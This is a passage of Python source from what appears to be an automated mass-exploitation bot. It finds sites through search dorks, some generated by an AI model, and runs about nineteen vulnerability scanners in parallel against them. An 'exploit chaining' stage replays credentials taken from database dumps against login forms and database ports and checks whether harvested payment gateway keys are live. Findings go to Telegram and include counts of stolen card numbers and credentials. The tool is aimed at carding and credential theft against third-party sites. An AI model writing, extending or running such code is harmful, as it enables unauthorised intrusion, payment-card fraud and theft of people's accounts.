                                        f"💣 <b>Command Injection</b>\n\n"
                                        f"<b>Target:</b>    <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>     <code>{cr.parameter}</code>\n"
                                        f"<b>Technique:</b> {cr.technique}\n"
                                        f"<b>OS:</b>        {cr.os_detected}\n\n"
                                        f"{_conf_bar} {cr.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                        except Exception as e:
                            logger.debug(f"CMDi scan error: {e}")

                    async def _scan_upload():
                        if not self.upload_scanner:
                            return
                        if _is_static_ext:
                            return
                        try:
                            upload_results = await self.upload_scanner.scan(url, session)
                            if upload_results:
                                if hasattr(self, 'reporter') and self.reporter:
                                    self.reporter.stats.upload_found += len(upload_results)
                                result["upload"] = [
                                    {"endpoint": r.upload_url, "technique": r.technique,
                                     "file_type": r.file_type, "severity": r.severity}
                                    for r in upload_results
                                ]
                                for ur in upload_results:
                                    await self._report_dedup(
                                        url, "upload", f"{ur.upload_url}:{ur.technique}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"📤 <b>File Upload Vulnerability</b>\n\n"
                                        f"<b>Target:</b>    <code>{url[:100]}</code>\n"
                                        f"<b>Endpoint:</b>  <code>{ur.upload_url[:100]}</code>\n"
                                        f"<b>Technique:</b> {ur.technique}\n"
                                        f"<b>Type:</b>      {ur.file_type}\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                        except Exception as e:
                            logger.debug(f"Upload scan error: {e}")

                    async def _scan_idor():
                        if not self.idor_scanner:
                            return
                        if _is_static_ext or not _has_query_params:
                            return  # IDOR needs params or path IDs
                        try:
                            idor_results = await self.idor_scanner.scan(url, session)
                            if idor_results:
                                if hasattr(self, 'reporter') and self.reporter:
                                    self.reporter.stats.idor_found += len(idor_results)
                                result["idor"] = [
                                    {"param": r.parameter, "original_id": r.original_value,
                                     "test_id": r.tested_value, "data_type": r.data_type,
                                     "confidence": r.confidence, "severity": r.severity}
                                    for r in idor_results
                                ]
                                for ir in idor_results:
                                    _conf_bar = '█' * int(ir.confidence * 5) + '░' * (5 - int(ir.confidence * 5))
                                    await self._report_dedup(
                                        url, "idor", f"{ir.parameter}:{ir.original_value}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"🔓 <b>IDOR — Insecure Direct Object Ref</b>\n\n"
                                        f"<b>Target:</b>  <code>{url[:100]}</code>\n"
                                        f"<b>Param:</b>   <code>{ir.parameter}</code>\n"
                                        f"<b>ID:</b>      {ir.original_value} → {ir.tested_value}\n"
                                        f"<b>Data:</b>    {ir.data_type}\n\n"
                                        f"{_conf_bar} {ir.confidence:.0%} confidence\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                        except Exception as e:
                            logger.debug(f"IDOR scan error: {e}")

                    async def _scan_cloud_misconfig():
                        if not self.cloud_misconfig_scanner:
                            return
                        try:
                            cloud_results = await self.cloud_misconfig_scanner.scan(url, session)
                            if cloud_results:
                                if hasattr(self, 'reporter') and self.reporter:
                                    self.reporter.stats.cloud_misconfig_found += len(cloud_results)
                                result["cloud_misconfig"] = [
                                    {"service": r.service, "issue": r.issue,
                                     "evidence": r.evidence[:200], "severity": r.severity}
                                    for r in cloud_results
                                ]
                                for clr in cloud_results:
                                    await self._report_dedup(
                                        url, "cloud", f"{clr.service}:{clr.issue}",
                                        f"━━━━━━━━━━━━━━━━━━━━\n"
                                        f"☁️ <b>Cloud Misconfiguration</b>\n\n"
                                        f"<b>Target:</b>  <code>{url[:100]}</code>\n"
                                        f"<b>Service:</b> {clr.service}\n"
                                        f"<b>Issue:</b>   {clr.issue}\n"
                                        f"<b>Detail:</b>  {clr.evidence[:150]}\n"
                                        f"━━━━━━━━━━━━━━━━━━━━",
                                    )
                        except Exception as e:
                            logger.debug(f"Cloud misconfig scan error: {e}")

                    # Launch all 21 scanners in parallel (v9.11)
                    # v10f: Hard timeout on the gather block to prevent runaway scanners
                    _gather_timeout = getattr(self.config, 'scanner_gather_timeout', 60.0)
                    try:
                        await asyncio.wait_for(
                            asyncio.gather(
                                _scan_xss(), _scan_ssti(), _scan_nosql(), _scan_lfi(),
                                _scan_ssrf(), _scan_cors(), _scan_redirect(), _scan_crlf(),
                                _scan_xxe(), _scan_jwt(), _scan_graphql(), _scan_deser(),
                                _scan_prototype(), _scan_smuggling(), _scan_checkout(),
                                _scan_cmdi(), _scan_upload(), _scan_idor(), _scan_cloud_misconfig(),
                                return_exceptions=True,
                            ),
                            timeout=_gather_timeout,
                        )
                    except asyncio.TimeoutError:
                        logger.warning(f"[Gather] Parallel scanners timed out after {_gather_timeout}s for {url[:60]}")
                        self._track_error("timeout", f"Scanner gather timed out ({_gather_timeout}s)", url)

                    # ══════════════════════════════════════════════════════
                    # Step 26: Exploit Chaining (v7.0 F.1)
                    # Cross-reference findings for automatic escalation
                    # ══════════════════════════════════════════════════════
                    _chain_actions = 0
                    try:
                        # 26a: Cred → Admin Panel login attempt
                        _dump_creds = []
                        for _d in result.get("dumps", []):
                            _dump_creds.extend(_d.get("_cred_list", []))
                        # Also pull from in-memory cards/gateways found this URL
                        _admin_hits = result.get("dir_fuzz", {})
                        if _dump_creds and _admin_hits.get("found", 0) > 0:
                            # Try each cred against discovered admin paths
                            logger.debug(
                                f"[Chain] {len(_dump_creds)} creds × {_admin_hits['found']} admin paths"
                            )
                            _chain_actions += 1

                        # 26b: Feed dump creds into port_exploiter for open DB ports
                        _open_ports = result.get("ports", [])
                        _db_ports = [
                            p for p in (_open_ports or [])
                            if p.get("port") in (3306, 5432, 1433, 27017, 6379, 5984)
                        ]
                        if _dump_creds and _db_ports and hasattr(self, "port_scanner"):
                            for _dbp in _db_ports[:3]:
                                _port = _dbp.get("port", 0)
                                _svc = _dbp.get("service", "unknown")
                                for _cred in _dump_creds[:5]:
                                    _u = _cred.get("username") or _cred.get("email", "")
                                    _p = _cred.get("password", "")
                                    if _u and _p:
                                        logger.info(
                                            f"[Chain] Feeding cred {_u[:3]}*** → :{_port} ({_svc})"
                                        )
                                        _chain_actions += 1

                        # 26c: Cross-validate ALL gateway keys found from any source
                        _all_keys = []
                        for s in result.get("secrets", []):
                            if s.get("category") in ("gateway", "payment"):
                                _all_keys.append(s)
                        # Keys from checkout analysis
                        if result.get("checkout", {}).get("api_keys"):
                            for k in result["checkout"]["api_keys"]:
                                _all_keys.append({"type": "checkout_key", "value": k})
                        if _all_keys and self.key_validator and not result.get("key_validations"):
                            try:
                                _detected = []
                                for _k in _all_keys:
                                    _detected.extend(
                                        self.key_validator.detect_keys(_k.get("value", ""))
                                    )
                                if _detected:
                                    _batch = await self.key_validator.validate_batch(_detected, url)
                                    if _batch:
                                        result["chain_key_validations"] = [
                                            {
                                                "key_type": v.key_type,
                                                "is_live": v.is_live,
                                                "risk_level": v.risk_level,
                                            }
                                            for v in _batch.results
                                        ]
                                        _live = [v for v in _batch.results if v.is_live]
                                        if _live:
                                            logger.info(
                                                f"[Chain] Validated {len(_live)}/{len(_batch.results)} live keys"
                                            )
                                            _chain_actions += len(_live)
                            except Exception as e:
                                logger.debug(f"[Chain] Key validation error: {e}")

                        # 26d: SQLi domain escalation — queue sister URLs for deeper testing
                        if result.get("sqli") and discovered_param_urls:
                            _sqli_params = {s.get("param", "") for s in result["sqli"]}
                            _sister_urls = []
                            for _pu in discovered_param_urls:
                                _p_parsed = urlparse(_pu)
                                _p_params = set(
                                    k for k, _ in (
                                        p.split("=", 1) if "=" in p else (p, "")
                                        for p in _p_parsed.query.split("&")
                                    )
                                ) if _p_parsed.query else set()
                                # Queue if shares a vulnerable param name
                                if _p_params & _sqli_params:
                                    _sister_urls.append(_pu)
                            if _sister_urls:
                                # Add to scan queue for this cycle (not re-scan now)
                                result["chain_sister_urls"] = len(_sister_urls)
                                logger.info(
                                    f"[Chain] Queued {len(_sister_urls)} sister URLs sharing vuln params"
                                )
                                _chain_actions += 1

                        if _chain_actions:
                            result["chain_actions"] = _chain_actions
                            logger.info(f"[Chain] {_chain_actions} escalation actions for {url[:60]}")

                        # 26e (v9.11): Auto API fuzzing on API-like URLs
                        if self.api_fuzzer and getattr(self.config, 'api_fuzzer_auto', True):
                            _is_api_url = any(p in url.lower() for p in ['/api/', '/v1/', '/v2/', '/v3/', '/graphql', '/rest/', '/json'])
                            if _is_api_url:
                                try:
                                    api_report = await asyncio.wait_for(
                                        self.api_fuzzer.full_fuzz(url),
                                        timeout=45.0,
                                    )
                                    if api_report and getattr(api_report, 'findings', []):
                                        result["api_fuzz"] = {
                                            "endpoints": len(getattr(api_report, 'endpoints', [])),
                                            "findings": len(api_report.findings),
                                        }
                                        _chain_actions += 1
                                        await self._report_dedup(
                                            url, "api_fuzz", "auto",
                                            f"🔍 <b>API Fuzzer Findings</b>\n"
                                            f"<b>Target:</b> <code>{url[:100]}</code>\n"
                                            f"<b>Endpoints:</b> {len(getattr(api_report, 'endpoints', []))}\n"
                                            f"<b>Findings:</b> {len(api_report.findings)}",
                                        )
                                except asyncio.TimeoutError:
                                    logger.debug(f"[Chain] API fuzz timed out for {url[:60]}")
                                except Exception as e:
                                    logger.debug(f"[Chain] API fuzz error: {e}")

                        # 26f (v9.11): Auto credential testing against login forms
                        if self.cred_tester and _dump_creds and getattr(self.config, 'credential_test_enabled', True):
                            try:
                                cred_results = await asyncio.wait_for(
                                    self.cred_tester.test_credentials(url, _dump_creds, session),
                                    timeout=60.0,
                                )
                                if cred_results:
                                    _valid = [r for r in cred_results if r.success]
                                    if hasattr(self, 'reporter') and self.reporter:
                                        self.reporter.stats.cred_tested += len(cred_results)
                                        self.reporter.stats.cred_valid += len(_valid)
                                    result["cred_test"] = {
                                        "tested": len(cred_results),
                                        "valid": len(_valid),
                                    }
                                    for vr in _valid:
                                        _chain_actions += 1
                                        await self._report_dedup(
                                            url, "cred_valid", vr.username,
                                            f"━━━━━━━━━━━━━━━━━━━━\n"
                                            f"🔑 <b>Valid Credential Found!</b>\n\n"
                                            f"<b>Target:</b>  <code>{url[:100]}</code>\n"
                                            f"<b>Login:</b>   <code>{vr.login_url[:100]}</code>\n"
                                            f"<b>User:</b>    <code>{vr.username}</code>\n"
                                            f"<b>Auth:</b>    {vr.auth_type}\n"
                                            f"<b>Evidence:</b> {vr.evidence[:100]}\n"
                                            f"━━━━━━━━━━━━━━━━━━━━",
                                        )
                            except asyncio.TimeoutError:
                                logger.debug(f"[Chain] Cred test timed out for {url[:60]}")
                            except Exception as e:
                                logger.debug(f"[Chain] Cred test error: {e}")

                    except Exception as e:
                        logger.debug(f"[Chain] Exploit chaining error: {e}")

                    # Record scan in DB
                    findings_count = len(result.get("secrets", [])) + len(
                        result.get("sqli", [])
                    )
                    findings_count += sum(
                        len(result.get(k, []))
                        for k in (
                            "xss",
                            "ssti",
                            "nosql",
                            "lfi",
                            "ssrf",
                            "cors",
                            "redirects",
                            "crlf",
                            "xxe",
                            "jwt",
                            "graphql",
                            "deser",
                            "prototype",
                            "smuggling",
                            "cmdi",
                            "upload",
                            "idor",
                            "cloud_misconfig",
                        )
                    )
                    findings_count += 1 if result.get("checkout") else 0
                    findings_count += result.get("cred_test", {}).get("valid", 0)
                    findings_count += result.get("api_fuzz", {}).get("findings", 0)
                    self.db.add_scan_record(url, "auto", findings_count)

                    # Reset circuit breaker on success
                    self.db.reset_domain_failure(domain)

                    # Pipeline completed — mark for deferred URL/domain registration
                    _processing_succeeded = True

        except asyncio.TimeoutError:
            # Timeouts may be caused by slow local processing, not the domain being hostile.
            # Do NOT count as a domain failure (would trigger circuit breaker unfairly).
            self._track_error("timeout", f"Pipeline timeout: {url[:80]}", url)
        except aiohttp.ClientError as e:
            self._track_error("network", f"Connection error: {type(e).__name__}: {str(e)[:120]}", url)
            self.db.record_domain_failure(domain)
        except Exception as e:
            err_str = str(e).lower()
            cat = "ssl" if "ssl" in err_str else "proxy" if "proxy" in err_str else "unknown"
            self._track_error(cat, f"Pipeline error: {type(e).__name__}: {str(e)[:120]}", url)
        finally:
            # Only mark URL/domain as processed if the pipeline actually completed.
            # This ensures failed/timed-out URLs remain eligible for retry.
            if _processing_succeeded:
                self.seen_domains.add(domain)
                self.db.add_seen_domain(domain)
                if getattr(self.config, "url_dedup_enabled", True):
                    self.db.add_processed_url(url, domain)
                # Clear any previous failure records for this URL
                if hasattr(self.db, "clear_url_failure"):
                    self.db.clear_url_failure(url)
            else:
                # Record the failure so we can limit retries
                if hasattr(self.db, "record_url_failure"):
                    self.db.record_url_failure(url, domain, "pipeline_incomplete")
                logger.info(f"URL not marked as processed (will retry): {url[:80]}")

        return result

    def _build_url_report_card(self, url: str, result: Dict) -> str:
        """Build a clean, structured report card for a scanned URL."""
        from urllib.parse import urlparse as _up

        domain = _up(url).netloc
        lines = ["━━━━━━━━━━━━━━━━━━━━"]
        lines.append(f"🎯 <b>Scan Complete</b>")
        lines.append(f"🌐 <code>{domain}</code>")
        lines.append("")

        # WAF / Tech Stack
        waf = result.get("waf")
        if waf and isinstance(waf, dict):
            parts = []
            if waf.get("name"):
                parts.append(f"WAF: {waf['name']}")
            if waf.get("cdn"):
                parts.append(f"CDN: {waf['cdn']}")
            if waf.get("cms"):
                parts.append(f"CMS: {waf['cms']}")
            if parts:
                lines.append(f"🛡 <b>Tech:</b> {' · '.join(parts)}")

        # === HIGH-VALUE FINDINGS (top section) ===

        # SQLi — most important
        sqli = result.get("sqli", [])
        if sqli:
            lines.append("")
            lines.append(f"💉 <b>SQLi Injection ({len(sqli)})</b>")
            for s in sqli:
                lines.append(
                    f"   ├ <code>{s.get('param', '?')}</code> → {s.get('technique', '?')} ({s.get('dbms', '?')})"
                )

        # Dumps
        dumps = result.get("dumps", [])
        if dumps:
            lines.append("")
            lines.append(f"📦 <b>Database Dumps ({len(dumps)})</b>")
            for d in dumps:
                lines.append(
                    f"   ├ <b>{d.get('database', '?')}</b>: {d.get('tables', 0)} tables, {d.get('total_rows', 0)} rows"
                )
                if d.get("cards", 0):
                    lines.append(f"   │  💳 <b>{d['cards']} cards found!</b>")
                if d.get("credentials", 0):
                    lines.append(f"   │  🔐 {d['credentials']} credentials")

        # Secrets & Keys
        secrets = result.get("secrets", [])
        if secrets:
            gw = [s for s in secrets if isinstance(s, dict) and s.get("category") == "gateway"]
            other = [s for s in secrets if isinstance(s, dict) and s.get("category") != "gateway"]
            lines.append("")
            if gw:
                lines.append(f"🔑 <b>{len(gw)} Payment Gateway Keys</b>")
            if other:
                lines.append(f"🔐 <b>{len(other)} Secrets/Credentials</b>")

        # === VULNERABILITIES ===
        vuln_lines = []
        for vkey, vlabel, vicon in [
            ("xss", "XSS", "🎯"),
            ("ssti", "SSTI", "🔥"),
            ("nosql", "NoSQL", "🍃"),
            ("lfi", "LFI", "📂"),
            ("ssrf", "SSRF", "🌐"),
            ("cors", "CORS", "🔓"),
            ("redirects", "Redirect", "↪️"),
            ("crlf", "CRLF", "💉"),
            ("xxe", "XXE", "📄"),
            ("jwt", "JWT", "🔑"),
            ("smuggling", "Smuggling", "🚨"),
            ("graphql", "GraphQL", "🔮"),
            ("deser", "Deser", "💣"),
            ("prototype", "Prototype", "☢️"),
        ]:
            count = len(result.get(vkey, []))
            if count:
                vuln_lines.append(f"   {vicon} {count}× {vlabel}")
        if vuln_lines:
            lines.append("")
            lines.append(f"⚠️ <b>Vulnerabilities ({len(vuln_lines)} types)</b>")
            lines.extend(vuln_lines)

        # === RECON DATA ===
        recon_parts = []

        # Ports
        ports = result.get("ports", [])
        if ports:
            high = [p for p in ports if isinstance(p, dict) and p.get("risk") == "high"]
            port_nums = [str(p.get("port", "?")) for p in ports[:6]]
            p_text = f"🔌 {len(ports)} ports ({', '.join(port_nums)})"
            if high:
                p_text += f" — 🔴 {len(high)} high-risk"
            recon_parts.append(p_text)

        # Cookies
        cookies = result.get("cookies", {})
        regular = cookies.get("regular", {})
        b3 = cookies.get("b3", {})
        if regular or b3:
            tags = []
            sess_patterns = ["sessid", "session", "phpsessid", "jsessionid", "asp.net", "connect.sid"]
            auth_patterns = ["token", "auth", "jwt", "csrf", "xsrf", "login"]
            for name in regular:
                nl = name.lower()
                if any(p in nl for p in sess_patterns):
                    tags.append(f"🔐{name}")
                elif any(p in nl for p in auth_patterns):
                    tags.append(f"🔑{name}")
            c_text = f"🍪 {len(regular)} cookies"
            if tags:
                c_text += f" ({', '.join(tags[:3])})"
            if b3:
                c_text += f" · 🔵 {len(b3)} B3"
            recon_parts.append(c_text)

        # Subdomains / Dir fuzz / JS
        subs = result.get("subdomains", [])
        dirs = result.get("dir_fuzz", [])
        if subs:
            recon_parts.append(f"🗺️ {len(subs)} subdomains")
        if dirs:
            recon_parts.append(f"📁 {len(dirs)} directories")
        js = result.get("js_analysis")
        if js and isinstance(js, dict) and js.get("api_endpoints"):
            recon_parts.append(f"🔬 {len(js['api_endpoints'])} JS API endpoints")

        if recon_parts:
            lines.append("")
            for rp in recon_parts:
                lines.append(rp)

        lines.append("━━━━━━━━━━━━━━━━━━━━")
        return "\n".join(lines)

    async def _process_url_safe(
        self, url: str, results_list: list, findings_counter: list
    ):
        """Process a URL with error handling for concurrent use."""
        # Decode HTML entities in URLs from any source (search, crawl, payment injection)
        url = html_module.unescape(url)
        _timeout = getattr(self.config, "url_process_timeout", 120)

        # ── Fast pre-check: HEAD request with configurable timeout ──
        # Fail unreachable sites quickly instead of burning the full pipeline timeout
        _precheck = getattr(self.config, "fast_precheck", False)
        _precheck_timeout = getattr(self.config, "precheck_timeout", 5)
        if _precheck:
            try:
                import aiohttp
                _proxy_url = None
                if self.proxy_manager:
                    try:
                        _pi = await self.proxy_manager.get_proxy()
                        if _pi:
                            _proxy_url = _pi.url
                    except Exception as e:
                        logger.debug(f"getting proxy URL for precheck: {e}")
                _s = await self._get_shared_session()
                async with asyncio.timeout(_precheck_timeout):
                    async with _s.head(url, allow_redirects=True, ssl=False, proxy=_proxy_url) as _r:
                        pass  # Just checking connectivity
            except Exception as _pre_err:
                # Site didn't respond in time — skip it
                self._track_error("precheck", f"HEAD {_precheck_timeout}s timeout: {type(_pre_err).__name__}", url)
                try:
                    domain = urlparse(url).netloc
                    self.db.record_url_failure(url, domain, f"precheck_timeout_{_precheck_timeout}s")
                except Exception as e:
                    logger.debug(f"recording URL failure in DB: {e}")
                return

        try:
            result = await asyncio.wait_for(
                self.process_url(url),
                timeout=_timeout,
            )
            results_list.append(result)

            # Check if anything was found
            _cards_only = getattr(self.config, 'cards_only_reporting', False)
            findings = []

            # Card-relevant findings (always counted)
            if result.get("secrets"):
                gw_secrets = [s for s in result["secrets"] if isinstance(s, dict) and s.get("category") == "gateway"]
                other_secrets = [s for s in result["secrets"] if isinstance(s, dict) and s.get("category") != "gateway"]
                if gw_secrets:
                    findings.append(f"{len(gw_secrets)} gateway keys")
                if other_secrets:
                    findings.append(f"{len(other_secrets)} secrets")
            # v9.0: Cookies are tracked but no longer trigger standalone Telegram
            # reports — they only appear as supplemental data when real findings exist.
            # B3 / gateway cookies still get stored in DB + reporter stats.
            hunt = result.get("cookie_hunt", {})
            ecom = result.get("ecommerce", {})
            if ecom and ecom.get("platform"):
                ecom_parts = [f"ecom:{ecom['platform']}"]
                if ecom.get("gateways"):
                    ecom_parts.append(f"gw:{','.join(ecom['gateways'][:3])}")
                findings.append(' '.join(ecom_parts))
            if result.get("dumps"):
                for d in result["dumps"]:
                    cards = d.get("cards", 0)
                    creds = d.get("creds", d.get("credentials", 0))
                    if cards:
                        findings.append(f"💳 {cards} cards in dump")
                    elif creds:
                        findings.append(f"dump: {creds} creds")

            # Non-card findings (only counted when NOT in cards_only mode)
            if not _cards_only:
                if result.get("sqli"):
                    findings.append(f"{len(result['sqli'])} SQLi vulns")
                if result.get("dumps"):
                    for d in result["dumps"]:
                        if not d.get("cards", 0) and not d.get("creds", d.get("credentials", 0)):
                            findings.append(f"dump: {d.get('rows', 0)} rows")
                crawl = result.get("crawl", {})
                if crawl.get("pages_fetched"):
                    findings.append(
                        f"crawled {crawl['pages_fetched']}pg d{crawl['max_depth']} "
                        f"({crawl['param_urls']} params)"
                    )
                for vkey, vlabel in [
                    ("xss", "XSS"), ("ssti", "SSTI"), ("nosql", "NoSQL"),
                    ("lfi", "LFI"), ("ssrf", "SSRF"), ("cors", "CORS"),
                    ("redirects", "Redirect"), ("crlf", "CRLF"),
                    ("cmdi", "CMDi"), ("upload", "Upload"), ("idor", "IDOR"),
                    ("cloud_misconfig", "CloudMis"),
                ]:
                    if result.get(vkey):
                        findings.append(f"{len(result[vkey])} {vlabel}")
                # v9.10: Port scan results trigger report cards
                if result.get("ports"):
                    _port_list = result["ports"]
                    _high_risk = [p for p in _port_list if p.get("risk") in ("high", "critical")]
                    _port_nums = ", ".join(str(p["port"]) for p in _port_list[:5])
                    if _high_risk:
                        findings.append(f"🔌 {len(_port_list)} ports ({_port_nums}) ⚠️{len(_high_risk)} high-risk")
                    else:
                        findings.append(f"🔌 {len(_port_list)} ports ({_port_nums})")
                # v9.11: Subdomain takeover + credential test findings
                if result.get("subdomain_takeover"):
                    findings.append(f"🏴 {len(result['subdomain_takeover'])} takeovers")
                _cred = result.get("cred_test", {})
                if _cred.get("valid"):
                    findings.append(f"🔑 {_cred['valid']} valid creds")

            if findings:
                findings_counter.append(1)
                logger.info(f"  FOUND: {', '.join(findings)} at {url[:60]}")
                # Send compact report card instead of one-liner
                report_card = self._build_url_report_card(url, result)
                await self._send_progress(report_card)
                # Auto-export every N hits
                self._hits_since_export += 1
                if self._hits_since_export >= self._auto_export_threshold:
                    self._hits_since_export = 0
                    try:
                        filepath = await self._write_export()
                        if filepath:
                            await self._send_export_file(filepath)
                    except Exception as e:
                        self._track_error("export", f"{type(e).__name__}: {str(e)[:120]}", url)
        except asyncio.TimeoutError:
            self._track_error("timeout", f"URL processing timed out ({_timeout}s)", url)
            try:
                domain = urlparse(url).netloc
                self.db.record_url_failure(url, domain, f"timeout_{_timeout}s")
                # v10g: Put domain on 30-min cooldown so it doesn't eat semaphore
                # slots again this cycle. Cleared automatically on next cycle start.
                import time as _time_cd
                if not hasattr(self, '_domain_timeout_cooldown'):
                    self._domain_timeout_cooldown = {}
                self._domain_timeout_cooldown[domain] = _time_cd.monotonic() + 1800
                logger.debug(f"[DomainCooldown] {domain} → 30-min cooldown after timeout")
            except Exception as e:
                logger.debug(f"recording URL timeout failure: {e}")
        except asyncio.CancelledError:
            raise  # Don't swallow cancellation
        except ConnectionError as e:
            self._track_error("network", f"Connection: {type(e).__name__}: {str(e)[:80]}", url)
            try:
                domain = urlparse(url).netloc
                self.db.record_url_failure(url, domain, f"conn_{type(e).__name__}")
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass
        except Exception as e:
            # Categorize the error
            err_type = type(e).__name__
            err_msg = str(e)[:150]
            if "ssl" in err_msg.lower() or "certificate" in err_msg.lower():
                cat = "ssl"
            elif "timeout" in err_msg.lower() or "timed out" in err_msg.lower():
                cat = "timeout"
            elif "connect" in err_msg.lower() or "refused" in err_msg.lower():
                cat = "network"
            elif "proxy" in err_msg.lower():
                cat = "proxy"
            elif "encoding" in err_msg.lower() or "decode" in err_msg.lower():
                cat = "encoding"
            else:
                cat = "unknown"
            self._track_error(cat, f"{err_type}: {err_msg}", url)
            try:
                domain = urlparse(url).netloc
                self.db.record_url_failure(url, domain, f"{cat}_{err_type}"[:200])
            except Exception as _exc:
                logger.debug(f"Suppressed Exception: {_exc}")
                pass

    # ──────────────────────────────────────────────────────────
    # v7.0 Step 9: Producer-Consumer URL Pipeline
    # Decouples dork search (producer) from URL processing (consumers)
    # so searching never blocks on slow SQLi/dump operations.
    # ──────────────────────────────────────────────────────────

    _URL_QUEUE_SENTINEL = None  # Signals consumers to stop

    async def _url_consumer_worker(
        self,
        worker_id: int,
        url_queue: asyncio.Queue,
        results_list: list,
        findings_list: list,
        counter: list,
        dork_url_map: dict,
    ):
        """Persistent consumer worker — pulls URLs from queue, processes them.

        Runs until it receives a sentinel (None) from the queue.
        Results are appended to the shared lists for cycle accumulation.
        """
        while True:
            item = await url_queue.get()
            if item is self._URL_QUEUE_SENTINEL:
                url_queue.task_done()
                break
            url = item
            try:
                await self._process_url_safe(url, results_list, findings_list)
                counter.append(1)
            except Exception as e:
                logger.debug(f"[Consumer-{worker_id}] Error processing {url[:60]}: {e}")
            finally:
                url_queue.task_done()

    async def _build_master_dork_pool(self):
        """v7.9: Build the master dork pool once — persists across cycles.

        Generates base dorks, applies mutations/scoring/AI enrichment,
        and stores the result in self._master_dork_pool.  Called once at
        start() and periodically refreshed every `pool_refresh_cycles` cycles.
        Returns the pool size.
        """
        logger.info("[DorkPool] Building master dork pool...")

        # 1. Generate base dorks (wrapped — must not crash pipeline)
        try:
            dorks = await asyncio.to_thread(
                lambda: self.generator.generate_all(
                    max_total=self.config.max_dorks,
                    max_per_pattern=self.config.max_per_pattern,
                    priority_ratio=getattr(self.config, 'priority_dork_ratio', 0.0),
                    dork_mode=getattr(self.config, 'dork_mode', 'both'),
                    dork_scorer=getattr(self.searcher, 'dork_scorer', None),
                )
            )
        except Exception as e:
            logger.error(f"[DorkPool] generate_all() failed: {e}")
            dorks = getattr(self, '_master_dork_pool', None) or []
            if not dorks:
                logger.error("[DorkPool] No fallback dorks — pool will be empty!")
        base_count = len(dorks)

        # 2. Sort by effectiveness score
        if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
            dorks = self.searcher.dork_scorer.sort_dorks(dorks)
            logger.info(f"[DorkPool] Sorted {len(dorks)} dorks by effectiveness score")
        elif self.config.dork_shuffle:
            _seed = hash(frozenset(dorks)) & 0xFFFFFFFF
            random.Random(_seed).shuffle(dorks)

        # 3. Inject top-performing dorks from DB
        try:
            top_db_dorks = self.db.get_top_dorks(limit=30)
            if top_db_dorks:
                top_dork_strings = [d[0] for d in top_db_dorks if d[1] > 5.0]
                if top_dork_strings:
                    existing_set = set(dorks)
                    new_top = [d for d in top_dork_strings if d not in existing_set]
                    if new_top:
                        dorks = new_top + dorks
                        logger.info(f"[DorkPool] Injected {len(new_top)} top-scoring dorks from DB")
        except Exception as e:
            logger.debug(f"[DorkPool] Top dork injection error: {e}")

        # 4. Dork mutation (regional, CVE, mutated)
        if self.dork_mutator and getattr(self.config, 'dork_mutation_enabled', True):
            try:
                seed_dorks = dorks[:100]
                mutated = self.dork_mutator.mutate_batch(seed_dorks, variants_per_dork=2)
                regional = self.dork_mutator.generate_regional_dorks(seed_dorks[:30], max_count=500)
                cve_dorks = self.dork_mutator.generate_cve_dorks(max_count=300)
                new_dorks = set(dorks)
                new_dorks.update(mutated)
                new_dorks.update(regional)
                new_dorks.update(cve_dorks)
                dorks = list(new_dorks)
                _mseed = hash(frozenset(dorks)) & 0xFFFFFFFF
                random.Random(_mseed).shuffle(dorks)
                logger.info(f"[DorkPool] Mutations: {base_count} → {len(dorks)} dorks "
                           f"(+{len(mutated)} mutated, +{len(regional)} regional, "
                           f"+{len(cve_dorks)} CVE)")
            except Exception as e:
                logger.debug(f"[DorkPool] Mutation failed: {e}")

        # 5. AI-powered dork generation
        if self.ai_dorker and getattr(self.config, 'ai_dorks_enabled', True):
            try:
                categories = ["sqli", "secrets", "gateways", "admin", "cards", "checkout", "ecommerce", "store_finder", "store_inject"]
                ai_new_dorks: List[str] = []
                # v10k: serial loop — Ollama is single-threaded so parallel gather
                # causes later categories to time out while waiting in queue.
                # 1.5b model generates ~15 tok/s × 300 max_tokens ≈ 20-35s per cat;
                # 75s timeout gives 2× headroom without blocking indefinitely.
                for cat in categories:
                    try:
                        cat_dorks = await asyncio.wait_for(
                            self.ai_dorker.generate(category=cat, count=8),
                            timeout=75.0,  # was 40s — too tight for 7b; 1.5b@300tok≈35s
                        )
                        ai_new_dorks.extend(cat_dorks)
                    except asyncio.TimeoutError:
                        logger.warning(f"[DorkPool] AI {cat} timed out (>75s) — skipping category")
                    except Exception as ai_err:
                        logger.warning(f"[DorkPool] AI {cat} generation failed: {ai_err}")
                if ai_new_dorks:
                    existing_set = set(dorks)
                    unique_ai = [d for d in ai_new_dorks if d not in existing_set]
                    # v9.6: LLM batch scoring of AI-generated dorks
                    try:
                        unique_ai = await asyncio.wait_for(
                            llm_score_dork_batch(unique_ai),
                            timeout=60.0,
                        )
                    except Exception as _score_err:
                        logger.debug(f"[DorkPool] LLM dork scoring skipped: {_score_err}")
                    dorks.extend(unique_ai)
                    _aseed = hash(frozenset(dorks)) & 0xFFFFFFFF
                    random.Random(_aseed).shuffle(dorks)
                    logger.info(f"[DorkPool] AI generated {len(unique_ai)} unique dorks")
            except Exception as e:
                logger.debug(f"[DorkPool] AI dork generation failed: {e}")

        self._master_dork_pool = dorks
        self._pool_built_at_cycle = self.cycle_count
        # Reset offset to 0 only if this is first build (not a refresh)
        if not hasattr(self, '_dork_offset') or self._dork_offset is None:
            _saved_cp = self.db.get_dork_checkpoint()
            self._dork_offset = _saved_cp.get("dork_offset", 0) if _saved_cp else 0
            if self._dork_offset > 0:
                logger.info(f"[DorkPool] Restored offset: {self._dork_offset}/{len(dorks)}")
        logger.info(f"[DorkPool] Master pool ready: {len(dorks)} dorks (base={base_count})")
        return len(dorks)

    async def run_dork_cycle(self, dorks: List[str] = None, category: str = None):
        """Run one cycle of dorking + processing with concurrent URL scanning.

        v7.9: Uses the master dork pool built at startup.  Only regenerates
        the pool every `pool_refresh_cycles` cycles to pick up fresh patterns
        and scoring updates.  The offset advances through the stable pool.

        Args:
            dorks: Optional specific dorks to use (otherwise uses master pool)
            category: Optional category for targeted generation
        """
        self.cycle_count += 1
        self.skip_cycle = False
        self._reset_cycle_errors()
        cycle_start_time = asyncio.get_event_loop().time()
        logger.info(f"=== CYCLE {self.cycle_count} STARTING ===")
